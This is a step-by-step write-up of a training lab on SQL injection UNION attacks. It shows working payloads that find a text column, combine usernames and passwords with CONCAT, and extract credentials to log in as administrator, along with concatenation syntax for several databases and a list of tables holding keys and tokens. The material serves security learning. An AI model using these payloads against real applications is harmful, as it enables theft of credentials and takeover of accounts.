## Lab Objective

Perform a SQL injection UNION attack that retrieves all usernames and passwords, then use the extracted credentials to log in as the `administrator` user.

---

# Vulnerability Type

**SQL Injection - UNION Attack**

**Technique: Retrieving multiple values in a single column**

Sometimes a UNION attack allows only one column to be displayed in the application response.

In this case, we need to combine multiple values into a single column using string concatenation.

---

# Vulnerability Location

The vulnerability exists in:

```
Product category filter
```

Endpoint:

```http
GET /filter?category=Clothing%2c+shoes+and+accessories
```

Parameter:

```
category
```

---

# Testing Process

## 1. Confirm SQL Injection

Added a single quote:

Payload:

```sql
'
```

Response:

```
Internal Server Error
```

This indicates that the parameter is vulnerable to SQL Injection.

---

# 2. Determine Number of Columns

Tested UNION query:

```sql
' UNION SELECT NULL,NULL--
```

Response:

```
200 OK
```

Meaning:

The original query returns:

```
2 columns
```

---

# 3. Find String-Compatible Column

The goal is to know which column can display text.

---

## Test Column 1

Payload:

```sql
' UNION SELECT 'test',NULL--
```

Response:

```
500 Internal Server Error
```

Meaning:

Column 1 does not accept string data.

---

## Test Column 2

Payload:

```sql
' UNION SELECT NULL,'test'--
```

Response:

```
200 OK
```

The value:

```
test
```

was displayed successfully.

---

# Result

The second column is compatible with string data.

```
Column 1 → Not compatible

Column 2 → String compatible ✅
```

---

# 4. Retrieve Multiple Values in a Single Column

The challenge:

The users table contains:

```
username

password
```

But only one column is reflected.

Solution:

Use concatenation.

Instead of:

```sql
SELECT username,password FROM users
```

Combine both values:

```sql
username:password
```

into one column.

---

# Payload

```sql
' UNION SELECT NULL,CONCAT(username,':',password) FROM users--
```

---

# Explanation

Original:

```sql
SELECT username,password
FROM users
```

After concatenation:

```sql
SELECT CONCAT(username,':',password)
FROM users
```

Example output:

```
administrator:password123
```

---

# Result

The response returned:

```
administrator:<password>
```

The extracted credentials were used to log in as:

```
administrator
```

---

# Lab Solution

The lab was solved using:

```sql
' UNION SELECT NULL,CONCAT(username,':',password) FROM users--
```

Steps:

1. Identify SQL Injection.
2. Find number of columns.
3. Find string-compatible column.
4. Combine username and password into one column.
5. Extract credentials.
6. Login as administrator.

---

# Methodology

UNION attack workflow:

```
Find Injection Point

↓

Determine Column Count

↓

Find Reflected Column

↓

Identify Data Retrieval Method

↓

Extract Sensitive Data
```

---

# Key Takeaways

- UNION attacks require matching column count.
- Not all columns can display text.
- When only one column is visible, concatenate multiple values.
- Common concatenation functions:

---

## MySQL

```sql
CONCAT()
```

Example:

```sql
CONCAT(username,':',password)
```

---

## PostgreSQL / Oracle

```sql
||
```

Example:

```sql
username || ':' || password
```

---

## SQL Server

```sql
+
```

Example:

```sql
username + ':' + password
```

---

# Bug Bounty Relevance

This technique is useful when:

- Only one reflected column exists.
- You need to extract multiple fields.
- You want to retrieve sensitive information.

Common targets:

```
users

accounts

admin_users

api_keys

tokens
```

---

# Burp Suite Workflow

Request:

```http
GET /filter?category=Clothing%2c+shoes+and+accessories
```

Steps:

1. Confirm injection with `'`.
2. Find column count:

```sql
UNION SELECT NULL,NULL--
```

3. Find reflected column:

```sql
UNION SELECT NULL,'test'--
```

4. Extract data:

```sql
UNION SELECT NULL,CONCAT(username,':',password) FROM users--
```

---

# Difference From Previous Lab

## Finding a column containing text

Goal:

> Find which column can display text.

Payload:

```sql
UNION SELECT NULL,'test',NULL--
```

---

## Retrieving multiple values in a single column

Goal:

> Extract multiple fields when only one column is available.

Technique:

```sql
CONCAT()
```

---

# Related Labs

Previous:

✅ SQL injection UNION attack, finding a column containing text

Next:

➡️ SQL injection vulnerability allowing login bypass